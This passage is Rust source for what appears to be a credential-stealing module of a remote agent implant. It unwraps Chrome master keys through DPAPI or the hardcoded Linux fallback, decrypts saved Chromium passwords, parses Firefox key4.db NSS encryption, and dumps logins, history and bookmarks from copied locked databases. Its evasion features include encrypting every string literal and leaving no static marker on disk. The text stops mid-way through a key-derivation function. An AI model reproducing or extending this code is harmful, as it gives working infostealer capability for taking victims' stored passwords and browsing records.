// src/agent/scripting/crednative.rs
//
// Native browser-credential crypto for the extension engine.
//
// Chromium: master-key unwrap from Local State (DPAPI on Windows, PBKDF2
// fallback profile on Linux) and v10/v11 AES-256-GCM value decryption.
// Chrome >= 127 app-bound (v20) blobs are detected and reported honestly;
// full app-bound decryption needs Chrome's own IElevator COM service and
// is out of scope for an agent process.
//
// Firefox: full NSS chain. key4.db gives the global salt and the
// ASN.1-wrapped PBE entries (password-check in metadata.item2, master key
// in nssPrivate.a11). Legacy entries use pbeWithSha1AndTripleDES-CBC (NSS
// key3-style SHA1/HMAC derivation); modern entries use PBES2 with
// PBKDF2-HMAC-SHA256 and AES-256-CBC. logins.json values decrypt with the
// recovered master key.
//
// All database reads go through a locked-file snapshot: the DB plus its
// -wal/-shm/-journal sidecars are copied to a temp directory, the WAL is
// checkpointed into the copy, and only the copy is opened. The temp files
// are removed on every exit path.

use rhai::Engine;
#[cfg(feature = "dep-cred-native")]
use std::fs;
#[cfg(feature = "dep-cred-native")]
use std::path::{Path, PathBuf};
#[cfg(feature = "dep-cred-native")]
use base64::{Engine as _, engine::general_purpose::STANDARD as BASE64};
use crate::strcrypt_rt;
use strcrypt::aes_str;

// ── Byte-carrier decoding ───────────────────────────────────────────────────
// Script-facing byte arguments accept an explicit "hex:" / "b64:" prefix.
// Without a prefix, base64 is tried first (spec default), then plain hex.

#[cfg(feature = "dep-cred-native")]
fn decode_carrier(s: &str) -> Result<Vec<u8>, String> {
    let t = s.trim();
    if let Some(h) = t.strip_prefix("hex:") {
        return hex::decode(h.trim()).map_err(|e| format!("{}{}", aes_str!("Error: bad hex carrier: "), e));
    }
    if let Some(b) = t.strip_prefix("b64:") {
        return BASE64.decode(b.trim()).map_err(|e| format!("{}{}", aes_str!("Error: bad base64 carrier: "), e));
    }
    BASE64.decode(t)
        .or_else(|_| hex::decode(t))
        .map_err(|e| format!("{}{}", aes_str!("Error: carrier is neither base64 nor hex: "), e))
}

// ── Chromium AES-256-GCM (v10/v11) ──────────────────────────────────────────
// Blob layout: "v10"|"v11" || nonce[12] || ciphertext || tag[16].
// "v20" means Chrome >= 127 app-bound encryption; the key is tied to the
// browser's own binary path through the IElevator COM service and cannot
// be recovered by an agent process - fail honestly.

#[cfg(feature = "dep-cred-native")]
fn chrome_gcm_decrypt(blob: &[u8], key: &[u8]) -> Result<Vec<u8>, String> {
    use aes_gcm::{aead::Aead, Aes256Gcm, KeyInit, Nonce};
    if blob.len() >= 3 && &blob[..3] == b"v20" {
        return Err(aes_str!("Error: v20 app-bound blob (Chrome >= 127): decryption requires the browser's IElevator COM service, not available to this process"));
    }
    if blob.len() < 3 + 12 + 16 + 1 {
        return Err(aes_str!("Error: blob too short for v10/v11 AES-GCM"));
    }
    if &blob[..3] != b"v10" && &blob[..3] != b"v11" {
        return Err(aes_str!("Error: no v10/v11 prefix (legacy DPAPI blob - use internal_dpapi_decrypt on Windows)"));
    }
    if key.len() != 32 {
        return Err(format!("{}{}", aes_str!("Error: AES-256-GCM key must be 32 bytes, got "), key.len()));
    }
    let cipher = Aes256Gcm::new_from_slice(key)
        .map_err(|e| format!("{}{}", aes_str!("Error: bad key: "), e))?;
    cipher
        .decrypt(Nonce::from_slice(&blob[3..15]), &blob[15..])
        .map_err(|_| aes_str!("Error: AES-GCM decrypt failed (wrong key or corrupted blob)"))
}

// ── Chromium master key from Local State ────────────────────────────────────
// os_crypt.encrypted_key: base64("DPAPI" || DPAPI blob) -> 32-byte key.
// os_crypt.app_bound_encrypted_key: base64("APPB" || ...); Chrome >= 127.
// No os_crypt section at all: Linux fallback profile, where Chrome derives
// a 16-byte AES-128-CBC key via PBKDF2-HMAC-SHA1("peanuts","saltysalt",1).

#[cfg(feature = "dep-cred-native")]
fn masterkey_from_local_state(local_state_json: &str) -> Result<Vec<u8>, String> {
    let v: serde_json::Value = serde_json::from_str(local_state_json.trim())
        .map_err(|e| format!("{}{}", aes_str!("Error: Local State JSON parse failed: "), e))?;
    let os_crypt = &v["os_crypt"];

    if let Some(ek) = os_crypt["encrypted_key"].as_str() {
        let raw = BASE64.decode(ek.trim())
            .map_err(|e| format!("{}{}", aes_str!("Error: encrypted_key base64: "), e))?;
        let body = if raw.len() > 5 && &raw[..5] == b"DPAPI" { &raw[5..] } else { &raw[..] };
        return dpapi_unwrap_key(body);
    }

    if let Some(ab) = os_crypt["app_bound_encrypted_key"].as_str() {
        let raw = BASE64.decode(ab.trim())
            .map_err(|e| format!("{}{}", aes_str!("Error: app_bound_encrypted_key base64: "), e))?;
        let body = if raw.len() > 4 && &raw[..4] == b"APPB" { &raw[4..] } else { &raw[..] };
        // Some builds still accept plain DPAPI on the app-bound material;
        // try it before reporting the honest unsupported case.
        #[cfg(target_os = "windows")]
        {
            if let Ok(key) = dpapi_unprotect(body) {
                if key.len() == 32 {
                    return Ok(key);
                }
            }
        }
        let _ = body;
        return Err(aes_str!("Error: app-bound key (Chrome >= 127): unwrap requires the browser's IElevator COM service and the browser's own install path; not decryptable from this process"));
    }

    // No os_crypt key material: Linux-style profile without a system keyring.
    #[cfg(target_os = "linux")]
    {
        let mut key = [0u8; 16];
        pbkdf2::pbkdf2_hmac::<sha1::Sha1>(aes_str!("peanuts").as_bytes(), aes_str!("saltysalt").as_bytes(), 1, &mut key);
        return Ok(key.to_vec());
    }
    #[cfg(target_os = "macos")]
    return Err(aes_str!("Error: no os_crypt.encrypted_key in Local State; macOS uses the Keychain, which is not supported"));
    #[cfg(target_os = "windows")]
    return Err(aes_str!("Error: no os_crypt.encrypted_key in Local State"));
    #[cfg(not(any(target_os = "linux", target_os = "macos", target_os = "windows")))]
    return Err(aes_str!("Error: no os_crypt.encrypted_key in Local State and no fallback derivation on this platform"));
}

#[cfg(target_os = "windows")]
#[cfg(feature = "dep-cred-native")]
fn dpapi_unwrap_key(body: &[u8]) -> Result<Vec<u8>, String> {
    let key = dpapi_unprotect(body)?;
    if key.len() != 32 {
        return Err(format!("{}{}", aes_str!("Error: DPAPI-unwrapped key is not 32 bytes, got "), key.len()));
    }
    Ok(key)
}

#[cfg(not(target_os = "windows"))]
#[cfg(feature = "dep-cred-native")]
fn dpapi_unwrap_key(_body: &[u8]) -> Result<Vec<u8>, String> {
    Err(aes_str!("Error: os_crypt.encrypted_key is DPAPI-wrapped (Windows profile); DPAPI is not available on this platform"))
}

#[cfg(target_os = "windows")]
#[cfg(feature = "dep-cred-native")]
fn dpapi_unprotect(data: &[u8]) -> Result<Vec<u8>, String> {
    unsafe {
        use super::win_ffi::win_ext::*;
        let mut copy = data.to_vec();
        let blob_in = DataBlob { cb: copy.len() as DWORD, pb: copy.as_mut_ptr() };
        let mut blob_out = DataBlob { cb: 0, pb: std::ptr::null_mut() };
        let ok = CryptUnprotectData(
            &blob_in,
            std::ptr::null_mut(),
            std::ptr::null(),
            std::ptr::null_mut(),
            std::ptr::null_mut(),
            0,
            &mut blob_out,
        );
        if ok == 0 {
            return Err(format!("{}{})", aes_str!("Error: CryptUnprotectData failed ("), GetLastError()));
        }
        let pt = read_blob(blob_out.pb, blob_out.cb)?;
        if !blob_out.pb.is_null() {
            LocalFree(blob_out.pb as *mut std::ffi::c_void);
        }
        Ok(pt)
    }
}

/// Copy the payload out of a DPAPI DATA_BLOB out-pointer without ever
/// dereferencing a null/garbage pointer. cb == 0 yields an empty vec (valid
/// zero-length plaintext); cb > 0 with a null pb is an error - the caller
/// turns it into a clean script error instead of the access violation a
/// from_raw_parts(null, n) would cause (agents build panic=abort; an AV is
/// process death, not a recoverable error).
#[allow(dead_code)] // unused off-Windows / skeleton builds outside cfg(test)
#[cfg(feature = "dep-cred-native")]
pub(crate) unsafe fn read_blob(pb: *const u8, cb: u32) -> Result<Vec<u8>, String> {
    if cb == 0 {
        return Ok(Vec::new());
    }
    if pb.is_null() {
        return Err(aes_str!("Error: CryptUnprotectData succeeded but returned a null out-buffer"));
    }
    Ok(std::slice::from_raw_parts(pb, cb as usize).to_vec())
}

#[cfg(test)]
#[cfg(feature = "dep-cred-native")]
mod read_blob_tests {
    use super::read_blob;

    #[test]
    fn null_pointer_with_length_is_an_error() {
        let r = unsafe { read_blob(std::ptr::null(), 4) };
        assert!(r.is_err());
        assert!(r.unwrap_err().starts_with("Error:"));
    }

    #[test]
    fn zero_length_is_ok_even_with_null() {
        let r = unsafe { read_blob(std::ptr::null(), 0) };
        assert_eq!(r.unwrap(), Vec::<u8>::new());
    }

    #[test]
    fn non_null_copies_exactly_cb_bytes() {
        let v = vec![0xdeu8, 0xad, 0xbe, 0xef, 0x01];
        let r = unsafe { read_blob(v.as_ptr(), 4) };
        assert_eq!(r.unwrap(), vec![0xdeu8, 0xad, 0xbe, 0xef]);
    }
}

// ── Locked-SQLite snapshot ──────────────────────────────────────────────────
// Copy the database and its WAL sidecars to a private temp directory,
// checkpoint the WAL into the copy, then read the consolidated bytes.
// A running browser keeps its locks on the originals; the copy is ours.

#[cfg(feature = "dep-cred-native")]
struct TempDirGuard(PathBuf);
#[cfg(feature = "dep-cred-native")]
impl Drop for TempDirGuard {
    fn drop(&mut self) {
        let _ = fs::remove_dir_all(&self.0);
    }
}

#[cfg(feature = "dep-cred-native")]
fn fresh_temp_dir() -> Result<(PathBuf, TempDirGuard), String> {
    // UUID-only directory name: no static marker in the temp directory.
    let dir = std::env::temp_dir().join(uuid::Uuid::new_v4().to_string());
    fs::create_dir_all(&dir).map_err(|e| format!("{}{}", aes_str!("Error: temp dir create failed: "), e))?;
    let guard = TempDirGuard(dir.clone());
    Ok((dir, guard))
}

#[cfg(feature = "dep-cred-native")]
pub(crate) fn sqlite_locked_read_bytes(path: &str) -> Result<Vec<u8>, String> {
    let src = Path::new(path);
    if !src.is_file() {
        return Err(format!("{}{}", aes_str!("Error: not a file: "), path));
    }
    let (dir, _guard) = fresh_temp_dir()?;
    let dst = dir.join(aes_str!("db"));
    fs::copy(src, &dst).map_err(|e| format!("{}{}: {}", aes_str!("Error: copy failed for "), path, e))?;
    // Sidecars: without the WAL the snapshot silently misses recent rows.
    for suffix in ["-wal", "-shm", "-journal"] {
        let side = format!("{}{}", path, suffix);
        if Path::new(&side).is_file() {
            let _ = fs::copy(&side, dir.join(format!("db{}", suffix)));
        }
    }
    // Open the private copy read-write and fold any copied WAL into the
    // main file image so the returned bytes stand alone.
    {
        let conn = rusqlite::Connection::open_with_flags(
            &dst,
            rusqlite::OpenFlags::SQLITE_OPEN_READ_WRITE | rusqlite::OpenFlags::SQLITE_OPEN_NO_MUTEX,
        )
        .map_err(|e| format!("{}{}", aes_str!("Error: snapshot open failed (source may be corrupt): "), e))?;
        let _ = conn.execute_batch(&aes_str!("PRAGMA wal_checkpoint(TRUNCATE);"));
    }
    fs::read(&dst).map_err(|e| format!("{}{}", aes_str!("Error: snapshot read failed: "), e))
}

// Run a query closure against an in-memory database image by materializing
// it to a short-lived temp file opened read-only. Always cleaned up.
#[cfg(feature = "dep-cred-native")]
pub(crate) fn with_temp_db<F, T>(bytes: &[u8], f: F) -> Result<T, String>
where
    F: FnOnce(&rusqlite::Connection) -> Result<T, String>,
{
    let (dir, _guard) = fresh_temp_dir()?;
    let db = dir.join(aes_str!("db"));
    fs::write(&db, bytes).map_err(|e| format!("{}{}", aes_str!("Error: temp db write failed: "), e))?;
    let conn = rusqlite::Connection::open_with_flags(
        &db,
        rusqlite::OpenFlags::SQLITE_OPEN_READ_ONLY | rusqlite::OpenFlags::SQLITE_OPEN_NO_MUTEX,
    )
    .map_err(|e| format!("{}{}", aes_str!("Error: temp db open failed: "), e))?;
    f(&conn)
}

// List the columns of a table; empty when the table does not exist.
#[cfg(feature = "dep-cred-native")]
fn table_columns(conn: &rusqlite::Connection, table: &str) -> Vec<String> {
    let mut stmt = match conn.prepare(&format!("PRAGMA table_info(\"{}\")", table)) {
        Ok(s) => s,
        Err(_) => return Vec::new(),
    };
    stmt.query_map([], |r| r.get::<_, String>(1))
        .ok()
        .map(|rows| rows.filter_map(|r| r.ok()).collect())
        .unwrap_or_default()
}

// ── Chromium Login Data ─────────────────────────────────────────────────────
// Schema-tolerant: the logins table is probed for the columns it actually
// has. password_value is decrypted with the master key when one is given;
// otherwise the raw blob is reported as hex for offline work.
// (SQL format strings stay plaintext: aes_str! encrypts literals only and
// these queries are assembled from dynamic column names.)

#[cfg(feature = "dep-cred-native")]
fn parse_login_data(bytes: &[u8], key: Option<&[u8]>) -> Result<serde_json::Value, String> {
    with_temp_db(bytes, |conn| {
        let cols = table_columns(conn, "logins");
        if cols.is_empty() {
            return Err(aes_str!("Error: no logins table (not a Login Data database)"));
        }
        let has = |c: &str| cols.iter().any(|x| x == c);
        let url_col = if has("origin_url") { "origin_url" } else if has("signon_realm") { "signon_realm" } else { "" };
        if url_col.is_empty() || !has("username_value") || !has("password_value") {
            return Err(aes_str!("Error: logins table lacks required columns"));
        }
        let sql = format!(
            "SELECT {u}, username_value, hex(password_value), {dc}, {dl}, {tu} FROM logins ORDER BY {u} LIMIT 5000",
            u = url_col,
            dc = if has("date_created") { "date_created" } else { "0" },
            dl = if has("date_last_used") { "date_last_used" } else { "0" },
            tu = if has("times_used") { "times_used" } else { "0" },
        );
        let mut stmt = conn.prepare(&sql).map_err(|e| format!("{}{}", aes_str!("Error: "), e))?;
        let rows = stmt
            .query_map([], |row| {
                Ok((
                    row.get::<_, String>(0).unwrap_or_default(),
                    row.get::<_, String>(1).unwrap_or_default(),
                    row.get::<_, String>(2).unwrap_or_default(),
                    row.get::<_, i64>(3).unwrap_or(0),
                    row.get::<_, i64>(4).unwrap_or(0),
                    row.get::<_, i64>(5).unwrap_or(0),
                ))
            })
            .map_err(|e| format!("{}{}", aes_str!("Error: "), e))?;

        let mut out = Vec::new();
        for r in rows.flatten() {
            let (url, user, pw_hex, created, last_used, times) = r;
            let mut password = String::new();
            let mut note = String::new();
            let blob = hex::decode(&pw_hex).unwrap_or_default();
            if blob.is_empty() {
                note = aes_str!("empty_password");
            } else if blob.len() >= 3 && &blob[..3] == b"v20" {
                note = aes_str!("app_bound_v20_unsupported");
            } else if blob.len() >= 3 && (&blob[..3] == b"v10" || &blob[..3] == b"v11") {
                match key {
                    // Windows/master key: AES-256-GCM.
                    Some(k) if k.len() == 32 => match chrome_gcm_decrypt(&blob, k) {
                        Ok(pt) => password = String::from_utf8_lossy(&pt).to_string(),
                        Err(e) => note = e,
                    },
                    // Linux fallback key (16 bytes): AES-128-CBC, IV = 16 spaces.
                    Some(k) if k.len() == 16 && blob.len() >= 3 + 16 => {
                        match aes128_cbc_decrypt(k, &[0x20u8; 16], &blob[3..]) {
                            Ok(pt) => password = String::from_utf8_lossy(&pt).to_string(),
                            Err(e) => note = e,
                        }
                    }
                    Some(_) => note = aes_str!("bad_master_key_length"),
                    None => note = aes_str!("no_master_key"),
                }
            } else {
                // Legacy: raw CryptProtectData output (Windows) or unknown.
                note = aes_str!("legacy_dpapi_blob");
            }
            let mut row_json = serde_json::json!({
                aes_str!("url").as_str(): url,
                aes_str!("username").as_str(): user,
                aes_str!("password").as_str(): password,
                aes_str!("date_created").as_str(): created,
                aes_str!("date_last_used").as_str(): last_used,
                aes_str!("times_used").as_str(): times,
            });
            if !note.is_empty() {
                row_json[aes_str!("note").as_str()] = serde_json::Value::String(note);
                row_json[aes_str!("password_encrypted").as_str()] = serde_json::Value::String(pw_hex);
            }
            out.push(row_json);
        }
        Ok(serde_json::Value::Array(out))
    })
}

// ── Browser history (Chromium urls / Firefox moz_places) ────────────────────
// The schema is detected from the tables present; missing columns degrade
// to defaults instead of failing the whole query.

#[cfg(feature = "dep-cred-native")]
fn parse_history(bytes: &[u8]) -> Result<serde_json::Value, String> {
    with_temp_db(bytes, |conn| {
        let urls_cols = table_columns(conn, "urls");
        let moz_cols = table_columns(conn, "moz_places");
        let (schema, sql) = if !urls_cols.is_empty() {
            let has = |c: &str| urls_cols.iter().any(|x| x == c);
            (
                aes_str!("chromium"),
                format!(
                    "SELECT url, {t}, {vc}, {lv} FROM urls ORDER BY {lv} DESC LIMIT 5000",
                    t = if has("title") { "title" } else { "''" },
                    vc = if has("visit_count") { "visit_count" } else { "0" },
                    lv = if has("last_visit_time") { "last_visit_time" } else { "id" },
                ),
            )
        } else if !moz_cols.is_empty() {
            let has = |c: &str| moz_cols.iter().any(|x| x == c);
            (
                aes_str!("firefox"),
                format!(
                    "SELECT url, {t}, {vc}, {lv} FROM moz_places WHERE hidden = 0 ORDER BY {lv} DESC LIMIT 5000",
                    t = if has("title") { "title" } else { "''" },
                    vc = if has("visit_count") { "visit_count" } else { "0" },
                    lv = if has("last_visit_date") { "last_visit_date" } else { "id" },
                ),
            )
        } else {
            return Err(aes_str!("Error: no urls or moz_places table (not a history database)"));
        };
        let mut stmt = conn.prepare(&sql).map_err(|e| format!("{}{}", aes_str!("Error: "), e))?;
        let rows = stmt
            .query_map([], |row| {
                Ok(serde_json::json!({
                    aes_str!("url").as_str(): row.get::<_, String>(0).unwrap_or_default(),
                    aes_str!("title").as_str(): row.get::<_, String>(1).unwrap_or_default(),
                    aes_str!("visit_count").as_str(): row.get::<_, i64>(2).unwrap_or(0),
                    aes_str!("last_visit").as_str(): row.get::<_, i64>(3).unwrap_or(0),
                }))
            })
            .map_err(|e| format!("{}{}", aes_str!("Error: "), e))?;
        let out: Vec<serde_json::Value> = rows.flatten().collect();
        Ok(serde_json::json!({ aes_str!("schema").as_str(): schema, aes_str!("rows").as_str(): out }))
    })
}

// ── Bookmarks (Chromium JSON / Firefox places.sqlite) ───────────────────────
// Chromium Bookmarks is a JSON file; Firefox keeps bookmarks in
// places.sqlite (moz_bookmarks joined to moz_places). Autodetect on the
// SQLite magic header.

#[cfg(feature = "dep-cred-native")]
fn parse_bookmarks(bytes: &[u8]) -> Result<serde_json::Value, String> {
    if bytes.starts_with(b"SQLite format 3\0") {
        return parse_bookmarks_firefox(bytes);
    }
    let text = String::from_utf8_lossy(bytes);
    let v: serde_json::Value = serde_json::from_str(text.trim())
        .map_err(|e| format!("{}{}", aes_str!("Error: not a Bookmarks JSON or places.sqlite: "), e))?;
    let mut out = Vec::new();
    if let Some(roots) = v["roots"].as_object() {
        for (root_name, root) in roots {
            walk_bookmark_node(root, root_name, &mut out);
        }
    }
    Ok(serde_json::Value::Array(out))
}

#[cfg(feature = "dep-cred-native")]
fn walk_bookmark_node(node: &serde_json::Value, path: &str, out: &mut Vec<serde_json::Value>) {
    let name = node["name"].as_str().unwrap_or("");
    if node["type"].as_str() == Some("url") {
        if let Some(url) = node["url"].as_str() {
            out.push(serde_json::json!({
                aes_str!("name").as_str(): name,
                aes_str!("url").as_str(): url,
                aes_str!("folder").as_str(): path,
            }));
        }
        return;
    }
    if let Some(children) = node["children"].as_array() {
        let child_path = if name.is_empty() { path.to_string() } else { format!("{}/{}", path, name) };
        for c in children {
            walk_bookmark_node(c, &child_path, out);
        }
    }
}

#[cfg(feature = "dep-cred-native")]
fn parse_bookmarks_firefox(bytes: &[u8]) -> Result<serde_json::Value, String> {
    with_temp_db(bytes, |conn| {
        if table_columns(conn, "moz_bookmarks").is_empty()
            || table_columns(conn, "moz_places").is_empty()
        {
            return Err(aes_str!("Error: no moz_bookmarks/moz_places tables"));
        }
        // folder id -> title map so each bookmark reports its folder
        let mut folders: std::collections::HashMap<i64, String> = std::collections::HashMap::new();
        if let Ok(mut stmt) = conn.prepare("SELECT id, title FROM moz_bookmarks WHERE type = 2") {
            if let Ok(rows) = stmt.query_map([], |r| {
                Ok((r.get::<_, i64>(0).unwrap_or(0), r.get::<_, String>(1).unwrap_or_default()))
            }) {
                for r in rows.flatten() {
                    folders.insert(r.0, r.1);
                }
            }
        }
        let mut stmt = conn
            .prepare(
                "SELECT b.title, p.url, b.parent FROM moz_bookmarks b \
                 JOIN moz_places p ON p.id = b.fk WHERE b.type = 1 LIMIT 5000",
            )
            .map_err(|e| format!("{}{}", aes_str!("Error: "), e))?;
        let rows = stmt
            .query_map([], |row| {
                Ok((
                    row.get::<_, String>(0).unwrap_or_default(),
                    row.get::<_, String>(1).unwrap_or_default(),
                    row.get::<_, i64>(2).unwrap_or(0),
                ))
            })
            .map_err(|e| format!("{}{}", aes_str!("Error: "), e))?;
        let out: Vec<serde_json::Value> = rows
            .flatten()
            .map(|(name, url, parent)| {
                let folder = folders.get(&parent).cloned().unwrap_or_default();
                serde_json::json!({
                    aes_str!("name").as_str(): name,
                    aes_str!("url").as_str(): url,
                    aes_str!("folder").as_str(): folder,
                })
            })
            .collect();
        Ok(serde_json::Value::Array(out))
    })
}

// ── Minimal DER (ASN.1) reader ──────────────────────────────────────────────
// Just enough for NSS PBE structures: SEQUENCE, SET, OID, OCTET STRING,
// INTEGER. Long-form lengths are supported; tags are the single-byte,
// low-tag-number form used throughout PKCS#5/PKCS#12.

#[derive(Debug, Clone)]
#[cfg(feature = "dep-cred-native")]
struct DerNode {
    tag: u8,
    content: Vec<u8>,
    children: Vec<DerNode>,
}

#[cfg(feature = "dep-cred-native")]
fn parse_der(data: &[u8]) -> Result<(DerNode, usize), String> {
    if data.len() < 2 {
        return Err(aes_str!("Error: DER truncated at header"));
    }
    let tag = data[0];
    if tag & 0x1f == 0x1f {
        return Err(aes_str!("Error: multi-byte DER tags not supported"));
    }
    let b = data[1];
    let (len, hdr) = if b & 0x80 == 0 {
        (b as usize, 2usize)
    } else {
        let n = (b & 0x7f) as usize;
        if n == 0 || n > 4 || data.len() < 2 + n {
            return Err(aes_str!("Error: bad DER long-form length"));
        }
        let mut l = 0usize;
        for i in 0..n {
            l = (l << 8) | data[2 + i] as usize;
        }
        (l, 2 + n)
    };
    if data.len() < hdr + len {
        return Err(aes_str!("Error: DER content truncated"));
    }
    let content = data[hdr..hdr + len].to_vec();
    // Constructed bit set: parse the content as a sequence of children.
    let mut children = Vec::new();
    if tag & 0x20 != 0 {
        let mut off = 0usize;
        while off < content.len() {
            let (child, used) = parse_der(&content[off..])?;
            children.push(child);
            off += used;
        }
    }
    Ok((DerNode { tag, content, children }, hdr + len))
}

#[cfg(feature = "dep-cred-native")]
fn oid_to_string(content: &[u8]) -> String {
    if content.is_empty() {
        return String::new();
    }
    let mut parts = vec![(content[0] / 40).to_string(), (content[0] % 40).to_string()];
    let mut acc: u64 = 0;
    for &b in &content[1..] {
        acc = (acc << 7) | (b & 0x7f) as u64;
        if b & 0x80 == 0 {
            parts.push(acc.to_string());
            acc = 0;
        }
    }
    parts.join(".")
}

#[cfg(feature = "dep-cred-native")]
fn der_int_u32(node: &DerNode) -> Result<u32, String> {
    if node.tag != 0x02 || node.content.is_empty() || node.content.len() > 4 {
        return Err(aes_str!("Error: bad DER INTEGER"));
    }
    let mut v: u32 = 0;
    for &b in &node.content {
        v = (v << 8) | b as u32;
    }
    Ok(v)
}

// ── NSS PBE entry parsing ───────────────────────────────────────────────────
// Two wire shapes share one envelope:
// SEQUENCE { SEQUENCE { OID, params }, OCTET STRING ciphertext }
// Legacy (PKCS#12): OID pbeWithSha1AndTripleDES-CBC, params =
// SEQUENCE { OCTET STRING entry_salt, INTEGER iterations }.
// In key4.db entries the salt feeds the KDF; in logins.json values the
// same field carries the 3DES IV directly (master key already known).
// Modern: OID PBES2, params = SEQUENCE { kdf = SEQUENCE { OID PBKDF2,
// SEQUENCE { salt, iterations, keyLen, prf } }, enc = SEQUENCE { OID
// aes256-CBC, OCTET STRING iv } }.
// Direct-cipher login values: OID des-EDE3-CBC or aes256-CBC with the IV
// as the params OCTET STRING.

#[cfg(feature = "dep-cred-native")]
const OID_PBE_SHA1_3DES: &str = "1.2.840.113549.1.12.5.1.3";
#[cfg(feature = "dep-cred-native")]
const OID_PBES2: &str = "1.2.840.113549.1.5.13";
#[cfg(feature = "dep-cred-native")]
const OID_PBKDF2: &str = "1.2.840.113549.1.5.12";
#[cfg(feature = "dep-cred-native")]
const OID_HMAC_SHA256: &str = "1.2.840.113549.2.9";
#[cfg(feature = "dep-cred-native")]
const OID_AES256_CBC: &str = "2.16.840.1.101.3.4.1.42";
#[cfg(feature = "dep-cred-native")]
const OID_DES_EDE3_CBC: &str = "1.2.840.113549.3.7";

#[derive(Debug, Clone, PartialEq)]
#[cfg(feature = "dep-cred-native")]
enum NssScheme {
    // PKCS#12 pbeWithSha1AndTripleDES-CBC; salt+iterations for key4 KDF,
    // or the salt field as the direct IV for login values.
    PbeSha1TripleDes,
    // PBES2 with PBKDF2-HMAC-SHA256 and AES-256-CBC.
    Pbes2Aes256,
    // Direct ciphers (login values only).
    Aes256Cbc,
    DesEde3Cbc,
}

#[derive(Debug)]
#[cfg(feature = "dep-cred-native")]
struct PbeEntry {
    scheme: NssScheme,
    salt: Vec<u8>,
    iterations: u32,
    iv: Vec<u8>,
    ciphertext: Vec<u8>,
}

#[cfg(feature = "dep-cred-native")]
fn parse_pbe_entry(der: &[u8]) -> Result<PbeEntry, String> {
    let (top, _) = parse_der(der)?;
    if top.tag != 0x30 || top.children.len() != 2 {
        return Err(aes_str!("Error: bad PBE entry shape (expected SEQUENCE { algid, ct })"));
    }
    let alg = &top.children[0];
    let ct_node = &top.children[1];
    if alg.tag != 0x30 || alg.children.is_empty() || ct_node.tag != 0x04 {
        return Err(aes_str!("Error: bad PBE entry members"));
    }
    let oid = oid_to_string(&alg.children[0].content);
    let ciphertext = ct_node.content.clone();

    match oid.as_str() {
        OID_PBE_SHA1_3DES => {
            let params = alg.children.get(1).ok_or_else(|| aes_str!("Error: missing PBE params"))?;
            if params.tag != 0x30 || params.children.len() < 2 {
                return Err(aes_str!("Error: bad 3DES PBE params"));
            }
            let salt = params.children[0].content.clone();
            let iterations = der_int_u32(&params.children[1])?;
            let iv = salt.clone();
            Ok(PbeEntry { scheme: NssScheme::PbeSha1TripleDes, salt, iterations, iv, ciphertext })
        }
        OID_PBES2 => {
            let params = alg.children.get(1).ok_or_else(|| aes_str!("Error: missing PBES2 params"))?;
            if params.tag != 0x30 || params.children.len() < 2 {
                return Err(aes_str!("Error: bad PBES2 params"));
            }
            let kdf = &params.children[0];
            let enc = &params.children[1];
            if kdf.tag != 0x30 || kdf.children.len() < 2 {
                return Err(aes_str!("Error: bad PBES2 kdf"));
            }
            if oid_to_string(&kdf.children[0].content) != OID_PBKDF2 {
                return Err(aes_str!("Error: PBES2 kdf is not PBKDF2"));
            }
            let kp = &kdf.children[1];
            if kp.tag != 0x30 || kp.children.len() < 2 {
                return Err(aes_str!("Error: bad PBKDF2 params"));
            }
            let salt = kp.children[0].content.clone();
            let iterations = der_int_u32(&kp.children[1])?;
            // prf is optional (default hmac-sha1); require hmac-sha256 when present
            if let Some(prf) = kp.children.get(3) {
                let prf_oid = prf.children.get(0).map(|n| oid_to_string(&n.content)).unwrap_or_default();
                if !prf_oid.is_empty() && prf_oid != OID_HMAC_SHA256 {
                    return Err(format!("{}{}", aes_str!("Error: unsupported PBKDF2 PRF OID "), prf_oid));
                }
            }
            if enc.tag != 0x30 || enc.children.len() < 2 {
                return Err(aes_str!("Error: bad PBES2 encryption scheme"));
            }
            if oid_to_string(&enc.children[0].content) != OID_AES256_CBC {
                return Err(format!("{}{}", aes_str!("Error: unsupported PBES2 cipher OID "), oid_to_string(&enc.children[0].content)));
            }
            let iv = enc.children[1].content.clone();
            Ok(PbeEntry { scheme: NssScheme::Pbes2Aes256, salt, iterations, iv, ciphertext })
        }
        OID_AES256_CBC => {
            let iv = alg.children.get(1).map(|n| n.content.clone()).unwrap_or_default();
            Ok(PbeEntry { scheme: NssScheme::Aes256Cbc, salt: Vec::new(), iterations: 0, iv, ciphertext })
        }
        OID_DES_EDE3_CBC => {
            let iv = alg.children.get(1).map(|n| n.content.clone()).unwrap_or_default();
            Ok(PbeEntry { scheme: NssScheme::DesEde3Cbc, salt: Vec::new(), iterations: 0, iv, ciphertext })
        }
        other => Err(format!("{}{}", aes_str!("Error: unsupported PBE algorithm OID "), other)),
    }
}

// ── NSS crypto primitives ───────────────────────────────────────────────────

#[cfg(feature = "dep-cred-native")]
fn sha1_digest(data: &[u8]) -> [u8; 20] {
    use sha1::Digest;
    let mut h = sha1::Sha1::new();
    h.update(data);
    h.finalize().into()
}

#[cfg(feature = "dep-cred-native")]
fn hmac_sha1(key: &[u8], msg: &[u8]) -> [u8; 20] {
    use hmac::{Hmac, Mac};
    let mut m = <Hmac<sha1::Sha1> as Mac>::new_from_slice(key).expect("HMAC accepts any key length");
    m.update(msg);
    m.finalize().into_bytes().into()
}

// Legacy key3-style derivation used by pbeWithSha1AndTripleDES-CBC entries
// (http://www.drh-consultancy.demon.co.uk/key3.html). Returns (key24, iv8).
#[cfg(feature = "dep-cred-native")]
fn nss_legacy_derive(global_salt: &[u8], master_password: &[u8], entry_salt: &[u8]) -> ([u8; 24], [u8; 8]) {
    let mut hp_in = Vec::with_capacity(global_salt.len() + master_password.len());
    hp_in.extend_from_slice(global_salt);
    hp_in.extend_from_slice(master_password);
    let hp = sha1_digest(&hp_in);

    let mut pes = entry_salt.to_vec();
    pes.resize(20.max(entry_salt.len()), 0);

    let mut chp_in = Vec::with_capacity(hp.len() + entry_salt.len());
    chp_in.extend_from_slice(&hp);
    chp_in.extend_from_slice(entry_salt);
    let chp = sha1_digest(&chp_in);

    let mut m1 = Vec::with_capacity(pes.len() + entry_salt.len());
    m1.extend_from_slice(&pes);
    m1.extend_from_slice(entry_salt);
    let k1 = hmac_sha1(&chp, &m1);
    let tk = hmac_sha1(&chp, &pes);
    let mut m2 = Vec::with_capacity(tk.len() + entry_salt.len());
    m2.extend_from_slice(&tk);
    m2.extend_from_slice(entry_salt);
    let k2 = hmac_sha1(&chp, &m2);

    let mut k = [0u8; 40];
    k[..20].copy_from_slice(&k1);
    k[20..].copy_from_slice(&k2);
    let mut key = [0u8; 24];
